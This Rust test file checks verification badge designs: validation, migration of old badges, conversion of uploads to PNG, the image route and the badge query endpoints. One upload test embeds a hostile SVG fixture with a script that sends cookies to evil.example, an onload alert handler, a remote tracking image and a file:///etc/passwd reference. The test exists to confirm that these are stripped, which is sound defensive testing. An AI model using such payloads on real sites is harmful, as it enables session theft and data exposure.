//! Badge designs (badge design v1): the validator, one-line badges
//! migrated, images made from uploads, the image route, `getBadges` and `getSubjectBadges`.

use std::net::SocketAddr;

use super::designs::{self, Imports, SHAPES};
use super::images::{self, IconFetch};
use super::*;
use crate::admin::settings::registry::{self, Kind};
use crate::config::{BadgeDesign, BadgeFill, BadgeMark, BadgeMarkKind, BadgeOutline, BadgeShape, BadgeVariant};
use crate::test_support::fresh_db;

const IMAGE: &str = "https://prism.example/badges/0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef.png";

fn designed_badge(id: &str, design: BadgeDesign) -> BadgeConfig {
    BadgeConfig { id: id.into(), name: "A badge".into(), color: "#112233".into(), design: Some(design), ..BadgeConfig::default() }
}

fn problems(list: Vec<BadgeConfig>) -> Vec<String> {
    let mut out = Vec::new();
    config_problems(&VerificationConfig { badges: list, ..VerificationConfig::default() }, &mut out);
    out
}

fn solid(c: &str) -> BadgeFill {
    BadgeFill::Solid { color: c.into() }
}

/// A full design passes; each broken part is named; ids follow §4; the
/// default must be listed.
#[test]
fn designs_are_validated() {
    let full = BadgeDesign {
        shape: BadgeShape::Star,
        fill: BadgeFill::Gradient { from: "#FF0000".into(), to: "#0000FF".into(), angle: 359 },
        mark: Some(BadgeMark { kind: BadgeMarkKind::Text, value: Some("OK".into()), color: "#FFFFFF".into() }),
        outline: Some(BadgeOutline { color: "#000000".into(), width: 8 }),
        image: None,
        dark: Some(BadgeVariant { fill: Some(solid("#222222")), mark: Some(BadgeMark { kind: BadgeMarkKind::Glyph, value: Some("🦋".into()), color: "#FFFFFF".into() }), ..BadgeVariant::default() }),
    };
    let image = BadgeDesign { shape: BadgeShape::Image, image: Some(IMAGE.into()), dark: Some(BadgeVariant { image: Some(IMAGE.into()), ..BadgeVariant::default() }), ..BadgeDesign::default() };
    let ok = vec![shipped_default(), designed_badge("mods.team_1", full.clone()), designed_badge(&"x".repeat(64), image.clone())];
    assert_eq!(problems(ok), Vec::<String>::new());

    let bad = |d: BadgeDesign| problems(vec![shipped_default(), designed_badge("b", d)]);
    assert_eq!(bad(BadgeDesign { fill: BadgeFill::Gradient { from: "#FF0000".into(), to: "#0000FF".into(), angle: 360 }, ..full.clone() }).len(), 1, "angle");
    assert_eq!(bad(BadgeDesign { fill: solid("red"), ..full.clone() }).len(), 1, "colour");
    assert_eq!(bad(BadgeDesign { mark: Some(BadgeMark { kind: BadgeMarkKind::Text, value: Some("ABC".into()), color: "#FFFFFF".into() }), ..full.clone() }).len(), 1, "text of three");
    assert_eq!(bad(BadgeDesign { mark: Some(BadgeMark { kind: BadgeMarkKind::Glyph, value: Some(String::new()), color: "#FFFFFF".into() }), ..full.clone() }).len(), 1, "empty glyph");
    assert_eq!(bad(BadgeDesign { mark: Some(BadgeMark { kind: BadgeMarkKind::Check, value: Some("x".into()), color: "#FFF".into() }), ..full.clone() }).len(), 2, "check with a value, short colour");
    assert_eq!(bad(BadgeDesign { outline: Some(BadgeOutline { color: "#000000".into(), width: 0 }), ..full.clone() }).len(), 1, "width 0");
    assert_eq!(bad(BadgeDesign { outline: Some(BadgeOutline { color: "#000000".into(), width: 9 }), ..full.clone() }).len(), 1, "width over 4 px");
    assert_eq!(bad(BadgeDesign { image: Some(IMAGE.into()), ..full.clone() }).len(), 1, "an image on a star");
    assert_eq!(bad(BadgeDesign { image: None, ..image.clone() }).len(), 1, "image shape, no image");
    assert_eq!(bad(BadgeDesign { image: Some("https://elsewhere.example/i.png".into()), ..image.clone() }).len(), 1, "not uploaded here");
    assert_eq!(bad(BadgeDesign { dark: Some(BadgeVariant { fill: Some(solid("nope")), ..BadgeVariant::default() }), ..full }).len(), 1, "dark checked too");
    for id in ["a b", "a|b", "a,b", "a=b", "", &"x".repeat(65)] {
        assert_eq!(problems(vec![shipped_default(), designed_badge(id, image.clone())]).len(), 1, "{id:?}");
    }
    assert_eq!(problems(vec![designed_badge("mods", image)]), ["verification.badges: the default badge (verified) must be listed"]);
    assert_eq!(problems(Vec::new()), Vec::<String>::new(), "no list: the shipped default");

    // As the setting reads it: JSON, the colour from the fill when left
    // out; an unknown field or shape is refused.
    let ctx = registry::Context::default();
    let v = registry::parse(&Kind::Badges, r##"[{"id": "verified", "name": "V", "description": "", "design": {"shape": "seal", "fill": {"kind": "gradient", "from": "#AA0000", "to": "#0000AA", "angle": 45}}}]"##, &ctx).expect("json");
    assert_eq!(v[0]["color"], "#AA0000");
    assert!(registry::parse(&Kind::Badges, r#"[{"id": "verified", "design": {"shape": "blob"}}]"#, &ctx).is_err());
    assert!(registry::parse(&Kind::Badges, r##"[{"id": "verified", "colour": "#000000"}]"##, &ctx).is_err());
}

/// Every shape but `image` has a path that draws inside its 24x24 box, and
/// the table the page hands the designer is that one.
#[test]
fn shapes_draw_in_their_box() {
    for (shape, name, path) in SHAPES {
        assert_eq!(designs::shape_path(shape), path);
        assert_eq!(designs::shapes_json()["shapes"][name], path, "{name}");
        if shape == BadgeShape::Image {
            assert!(path.is_empty());
            continue;
        }
        let svg = format!(r##"<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" width="24" height="24"><path d="{path}" fill="#000"/></svg>"##);
        let png = images::to_png(svg.as_bytes()).expect(name);
        let (w, h, px) = decode(&png);
        assert_eq!((w, h), (512, 512));
        let inked = px.chunks_exact(4).filter(|p| p[3] > 0).count();
        assert!(inked > 512 * 512 / 10, "{name} draws too little: {inked}");
        // Nothing touches the box's edge rows: the path stays inside.
        let edge = |y: usize| px[y * 512 * 4..(y + 1) * 512 * 4].chunks_exact(4).filter(|p| p[3] > 128).count();
        assert!(edge(0) < 40 && edge(511) < 40, "{name} reaches the edge");
    }
}

fn decode(png: &[u8]) -> (u32, u32, Vec<u8>) {
    let mut d = png::Decoder::new(std::io::Cursor::new(png));
    d.set_transformations(png::Transformations::normalize_to_color8());
    let mut r = d.read_info().expect("png");
    let mut buf = vec![0; r.output_buffer_size()];
    let f = r.next_frame(&mut buf).expect("frame");
    assert_eq!(f.color_type, png::ColorType::Rgba);
    (f.width, f.height, buf[..f.buffer_size()].to_vec())
}

/// An SVG becomes a 512x512 PNG; its script is ignored and the image it
/// names is not fetched; a PNG is encoded again and scaled down; anything
/// else is refused.
#[test]
fn uploads_become_png() {
    let svg = br##"<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 10 10">
  <script>document.location = "https://evil.example/" + document.cookie;</script>
  <rect width="10" height="10" fill="#FF0000" onload="alert(1)"/>
  <image href="https://evil.example/track.png" x="0" y="0" width="10" height="10"/>
  <image xlink:href="file:///etc/passwd" x="0" y="0" width="10" height="10"/>
</svg>"##;
    let png = images::to_png(svg).expect("svg");
    assert!(png.starts_with(b"\x89PNG"));
    assert!(!png.windows(6).any(|w| w == b"script") && !png.windows(4).any(|w| w == b"evil"), "nothing of the SVG's text is kept");
    let (w, h, px) = decode(&png);
    assert_eq!((w, h), (512, 512));
    let mid = (256 * 512 + 256) * 4;
    assert_eq!(&px[mid..mid + 4], &[255, 0, 0, 255], "the rect drawn, nothing over it");

    // A PNG of 1024x256 with a text chunk: encoded again at 512x128.
    let mut big = Vec::new();
    {
        let mut e = png::Encoder::new(&mut big, 1024, 256);
        e.set_color(png::ColorType::Rgb);
        e.add_text_chunk("Comment".into(), "secret metadata".into()).expect("text");
        let mut w = e.write_header().expect("header");
        w.write_image_data(&vec![0x40; 1024 * 256 * 3]).expect("data");
    }
    let png = images::to_png(&big).expect("png");
    assert!(!png.windows(6).any(|w| w == b"secret"), "metadata dropped");
    let (w, h, px) = decode(&png);
    assert_eq!((w, h), (512, 128));
    let mid = (64 * 512 + 256) * 4;
    assert_eq!(&px[mid..mid + 4], &[0x40, 0x40, 0x40, 255]);

    assert!(images::to_png(b"GIF89a....").is_err());
    assert!(images::to_png(b"<svg").is_err(), "an SVG that does not parse");
    assert!(images::to_png(&vec![b' '; images::MAX_BYTES + 1]).is_err(), "over 1 MiB");
}

/// The icon fetch: one URL answers an SVG, any other fails.
struct Icons;

#[async_trait]
impl IconFetch for Icons {
    async fn fetch(&self, url: &str) -> Result<Vec<u8>, String> {
        if url == "https://icons.example/good.svg" {
            Ok(br##"<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 4 4"><rect width="4" height="4" fill="#00FF00"/></svg>"##.to_vec())
        } else {
            Err("HTTP 404".into())
        }
    }
}

/// The old one-line badges: parsed as before; the default keeps the stock
/// look, the others become a check of their colour; an icon URL is
/// fetched once into a stored image (on failure the badge stays a check
/// and the page notes it); the designer's copy is the migrated list.
#[tokio::test]
async fn one_line_badges_migrate() {
    let ctx = registry::Context::default();
    let text = "verified | Checked | #000000\nmods | Mods | #112233 | Moderators | https://icons.example/good.svg\nstaff | Staff | #445566 | | https://icons.example/gone.png\nplain | Plain | #778899";
    let v = registry::parse(&Kind::Badges, text, &ctx).expect("old lines");
    let list: Vec<BadgeConfig> = serde_json::from_value(v.clone()).expect("list");
    assert!(list.iter().all(|b| b.design.is_none()));
    assert_eq!(list[1].icon, "https://icons.example/good.svg");

    let none = Imports::new();
    let before = designs::designed(&list, &none);
    assert_eq!(before[0].design, Some(designs::shipped_design("#000000")), "the default's stock look");
    assert_eq!(before[3].design, Some(BadgeDesign { shape: BadgeShape::Check, fill: solid("#778899"), ..BadgeDesign::default() }));
    assert_eq!(before.iter().map(|b| b.order).collect::<Vec<_>>(), [0, 1, 2, 3]);
    let waiting = designs::editable(&list, &none);
    assert!(waiting[1].design.is_none() && waiting[1].icon == list[1].icon, "not fetched yet: kept as it was");

    let Some(db) = fresh_db("verification_badge_migrate").await else {
        return;
    };
    let live = LiveSettings::default();
    live.update(|l| l.verification_badges = list.clone());
    let ver = Verification::new(db.pool.clone(), live.clone(), None);
    assert_eq!(images::import_icons(&ver, &Icons, "prism.example").await.expect("import"), 2);
    assert_eq!(images::import_icons(&ver, &Icons, "prism.example").await.expect("again"), 0, "fetched once");
    let after = ver.badges();
    let mods = after[1].design.as_ref().expect("design");
    assert_eq!(mods.shape, BadgeShape::Image);
    let url = mods.image.clone().expect("image");
    let hash = designs::image_hash(&url).expect("ours").to_string();
    assert!(url.starts_with("https://prism.example/badges/"));
    let stored: Vec<u8> = sqlx::query_scalar("SELECT png FROM badge_images WHERE hash = $1").bind(&hash).fetch_one(&db.pool).await.expect("stored");
    assert_eq!(images::hash_of(&stored), hash);
    assert_eq!(after[2].design.as_ref().map(|d| d.shape), Some(BadgeShape::Check), "the failed fetch stays a check");
    let failed = designs::failed_imports(&list, &ver.imports());
    assert_eq!(failed, [("staff".to_string(), "https://icons.example/gone.png".to_string(), "HTTP 404".to_string())]);
    let edit = designs::editable(&list, &ver.imports());
    assert!(edit.iter().all(|b| b.design.is_some() && b.icon.is_empty()), "the designer's copy is migrated");
    let mut out = Vec::new();
    config_problems(&VerificationConfig { badges: edit.clone(), ..VerificationConfig::default() }, &mut out);
    assert_eq!(out, Vec::<String>::new(), "and saves as it is");

    // Unreferenced images go on a save, but not one just uploaded.
    let fresh = images::store(&db.pool, &images::to_png(br#"<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1 1"/>"#).expect("png")).await.expect("store");
    sqlx::query("UPDATE badge_images SET created_at = now() - interval '2 hours' WHERE hash = $1").bind(&hash).execute(&db.pool).await.expect("age");
    assert_eq!(images::delete_unreferenced(&ver).await.expect("delete"), 0, "the icon is drawn with; the upload is young");
    live.update(|l| l.verification_badges = vec![shipped_default()]);
    assert_eq!(images::delete_unreferenced(&ver).await.expect("delete"), 1);
    let left: Vec<String> = sqlx::query_scalar("SELECT hash FROM badge_images").fetch_all(&db.pool).await.expect("left");
    assert_eq!(left, [fresh]);
    db.drop_db().await;
}

async fn serve(app: crate::xrpc::AppState) -> String {
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.expect("bind");
    let addr = listener.local_addr().expect("addr");
    let routes = router(app.clone()).merge(images::router(app));
    tokio::spawn(async move {
        axum::serve(listener, routes.into_make_service_with_connect_info::<SocketAddr>()).await.expect("serve");
    });
    format!("http://{addr}")
}

/// Over HTTP: `/badges/<hash>.png` public and immutable, other names 404;
/// `getBadges` carries each badge's order and design, and the image as
/// `icon`.
#[tokio::test]
async fn image_route_and_get_badges() {
    use crate::kryphocron_glue::jwt::testing::{StubFetcher, verifier};
    let Some(db) = fresh_db("verification_badge_http").await else {
        return;
    };
    let h = crate::hydration::testing::hydrator(&db.pool, crate::aggregations::ScopeSets::default());
    let live = h.live().clone();
    h.set_verification(Verification::new(db.pool.clone(), live.clone(), None));
    let (auth, _drainer) = verifier(StubFetcher::default(), 10, 4);
    let app = crate::xrpc::AppState {
        hydrator: h,
        auth: std::sync::Arc::new(auth),
        limits: crate::xrpc::RateLimits::new(),
        enroller: None,
        trusted_proxy: "172.30.0.10".parse().expect("ip"),
        did_document: std::sync::Arc::new(json!({})),
        membership: Default::default(),
    };
    let base = serve(app).await;
    let png = images::to_png(br##"<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1 1"><rect width="1" height="1" fill="#123456"/></svg>"##).expect("png");
    let hash = images::store(&db.pool, &png).await.expect("store");
    let client = reqwest::Client::new();
    let r = client.get(format!("{base}/badges/{hash}.png")).send().await.expect("get");
    assert_eq!(r.status(), 200);
    let header = |r: &reqwest::Response, k: &str| r.headers().get(k).and_then(|v| v.to_str().ok()).unwrap_or_default().to_string();
    assert_eq!(header(&r, "cache-control"), "public, max-age=31536000, immutable");
    assert_eq!(header(&r, "content-type"), "image/png");
    assert_eq!(header(&r, "x-content-type-options"), "nosniff");
    assert_eq!(r.bytes().await.expect("body").as_ref(), png.as_slice());
    for bad in [format!("{}.png", "0".repeat(64)), format!("{hash}.svg"), "x.png".to_string(), format!("{}.png", hash.to_uppercase())] {
        assert_eq!(client.get(format!("{base}/badges/{bad}")).send().await.expect("get").status(), 404, "{bad}");
    }

    let url = images::url_of("prism.example", &hash);
    let get = || async { client.get(format!("{base}/xrpc/{GET_BADGES}")).send().await.expect("get").json::<Value>().await.expect("json") };
    assert_eq!(get().await, json!({"badges": []}), "off");
    live.update(|l| {
        l.verification_enabled = true;
        l.verification_badges = vec![
            shipped_default(),
            BadgeConfig { order: 2, ..designed_badge("later", BadgeDesign { shape: BadgeShape::Heart, fill: solid("#FF00AA"), ..BadgeDesign::default() }) },
            BadgeConfig { order: 1, ..designed_badge("pic", BadgeDesign { shape: BadgeShape::Image, image: Some(url.clone()), ..BadgeDesign::default() }) },
        ];
    });
    let v = get().await;
    let ids: Vec<&str> = v["badges"].as_array().expect("badges").iter().map(|b| b["id"].as_str().expect("id")).collect();
    assert_eq!(ids, ["verified", "pic", "later"], "by order, the default first");
    assert_eq!(v["badges"][0]["design"], json!({"shape": "seal", "fill": {"kind": "solid", "color": "#1D9BF0"}, "mark": {"kind": "check", "color": "#FFFFFF"}}));
    assert_eq!((&v["badges"][0]["order"], &v["badges"][0]["default"]), (&json!(0), &json!(true)));
    assert_eq!(v["badges"][1]["icon"], json!(url));
    assert_eq!(v["badges"][1]["design"]["image"], json!(url));
    assert_eq!(v["badges"][2]["design"]["shape"], "heart");
    assert_eq!((&v["badges"][2]["order"], v["badges"][2].get("icon")), (&json!(2), None));
    db.drop_db().await;
}

/// Over HTTP: `getSubjectBadges` answers what profile views carry in
/// `badges`: valid and invalid, in `getBadges` order, a subject without a
/// badge and a taken-down one left out, the DIDs deduplicated; empty while
/// off; 1 to 100 well-formed DIDs; cached for a minute.
#[tokio::test]
async fn get_subject_badges_batch() {
    use crate::kryphocron_glue::jwt::testing::{StubFetcher, verifier};
    const V: &str = "did:plc:vvvvvvvvvvvvvvvvvvvvvvvv";
    const ALICE: &str = "did:plc:aaaaaaaaaaaaaaaaaaaaaaaa";
    const BOB: &str = "did:plc:bbbbbbbbbbbbbbbbbbbbbbbb";
    const CAROL: &str = "did:plc:cccccccccccccccccccccccc";
    const DAVE: &str = "did:plc:dddddddddddddddddddddddd";
    let Some(db) = fresh_db("verification_subject_badges").await else {
        return;
    };
    let p = &db.pool;
    for (did, handle, name) in [(ALICE, "alice.test", "Alice"), (BOB, "bob.test", "Bob"), (CAROL, "carol.test", "Carol"), (DAVE, "dave.test", "Dave")] {
        crate::hydration::testing::actor(p, did, handle, name).await;
    }
    let insert = |uri: String, subject: &str, badge: Option<&str>, handle: &str, name: &str, at: &str| {
        let (subject, badge, handle, name, at) = (subject.to_string(), badge.map(str::to_string), handle.to_string(), name.to_string(), at.to_string());
        async move {
            sqlx::query("INSERT INTO verifications (uri, issuer, subject, badge, handle, display_name, created_at) VALUES ($1, $2, $3, $4, $5, $6, $7::timestamptz)")
                .bind(uri)
                .bind(V)
                .bind(subject)
                .bind(badge)
                .bind(handle)
                .bind(name)
                .bind(at)
                .execute(p)
                .await
                .expect("insert");
        }
    };
    // Alice's `mods` is older than her stock record, but `getBadges` lists
    // `verified` first.
    insert(format!("at://{V}/{BADGE_NSID}/3kmods"), ALICE, Some("mods"), "alice.test", "Alice", "2026-11-01T09:00:00Z").await;
    insert(format!("at://{V}/{NSID}/3kalice"), ALICE, None, "alice.test", "Alice", "2026-11-01T10:00:00Z").await;
    insert(format!("at://{V}/{NSID}/3kbob"), BOB, None, "bob.old", "Bob", "2026-11-01T10:00:00Z").await;
    insert(format!("at://{V}/{NSID}/3kdave"), DAVE, None, "dave.test", "Dave", "2026-11-01T10:00:00Z").await;
    let mut sets = crate::aggregations::ScopeSets { takedowns: std::sync::Arc::new(crate::moderation::takedowns::Takedowns::of([DAVE])), ..Default::default() };
    for d in [ALICE, BOB, CAROL, DAVE] {
        sets.scope.insert(d.into());
    }
    let h = crate::hydration::testing::hydrator(p, sets);
    let live = h.live().clone();
    live.update(|l| {
        l.verification_trusted = vec![TrustedVerifier { did: V.into(), kind: VerifierKind::Own, ..TrustedVerifier::default() }];
        l.verification_badges = vec![shipped_default(), designed_badge("mods", BadgeDesign { shape: BadgeShape::Heart, fill: solid("#FF00AA"), ..BadgeDesign::default() })];
    });
    h.set_verification(Verification::new(p.clone(), live.clone(), None));
    let (auth, _drainer) = verifier(StubFetcher::default(), 10, 4);
    let app = crate::xrpc::AppState {
        hydrator: h,
        auth: std::sync::Arc::new(auth),
        limits: crate::xrpc::RateLimits::new(),
        enroller: None,
        trusted_proxy: "172.30.0.10".parse().expect("ip"),
        did_document: std::sync::Arc::new(json!({})),
        membership: Default::default(),
    };
    let base = serve(app).await;
    let client = reqwest::Client::new();
    let get = |dids: Vec<String>| {
        let q: Vec<String> = dids.iter().map(|d| format!("dids={d}")).collect();
        let url = format!("{base}/xrpc/{GET_SUBJECT_BADGES}?{}", q.join("&"));
        let client = client.clone();
        async move {
            let r = client.get(url).send().await.expect("get");
            let status = r.status().as_u16();
            let cache = r.headers().get("cache-control").and_then(|v| v.to_str().ok()).unwrap_or_default().to_string();
            (status, cache, r.json::<Value>().await.expect("json"))
        }
    };
    let all = || [ALICE, BOB, CAROL, DAVE, ALICE].iter().map(|d| (*d).to_string()).collect::<Vec<_>>();

    let (status, cache, v) = get(all()).await;
    assert_eq!((status, cache.as_str(), v), (200, SUBJECT_BADGES_CACHE_CONTROL, json!({"subjects": []})), "off");
    assert_eq!(SUBJECT_BADGES_CACHE_CONTROL, "public, max-age=60");

    live.update(|l| l.verification_enabled = true);
    let (status, cache, v) = get(all()).await;
    assert_eq!((status, cache.as_str()), (200, "public, max-age=60"), "{v}");
    assert_eq!(
        v,
        json!({"subjects": [
            {"did": ALICE, "badges": [
                {"id": "verified", "issuer": V, "uri": format!("at://{V}/{NSID}/3kalice"), "isValid": true, "createdAt": "2026-11-01T10:00:00.000Z"},
                {"id": "mods", "issuer": V, "uri": format!("at://{V}/{BADGE_NSID}/3kmods"), "isValid": true, "createdAt": "2026-11-01T09:00:00.000Z"},
            ]},
            {"did": BOB, "badges": [
                {"id": "verified", "issuer": V, "uri": format!("at://{V}/{NSID}/3kbob"), "isValid": false, "createdAt": "2026-11-01T10:00:00.000Z"},
            ]},
        ]}),
        "Carol holds none, Dave is taken down, Alice once"
    );

    for bad in [Vec::new(), vec!["alice.test".to_string()], vec![ALICE.to_string(), "did:".to_string()], (0..101).map(|i| format!("did:plc:{i:0>24}")).collect()] {
        let (status, _, v) = get(bad.clone()).await;
        assert_eq!((status, v["error"].as_str()), (400, Some("InvalidRequest")), "{bad:?} {v}");
    }
    let (status, _, _) = get((0..100).map(|i| format!("did:plc:{i:0>24}")).collect()).await;
    assert_eq!(status, 200, "100 is allowed");

    live.update(|l| l.verification_enabled = false);
    let (_, _, v) = get(all()).await;
    assert_eq!(v, json!({"subjects": []}), "off again: empty at once");
    db.drop_db().await;
}
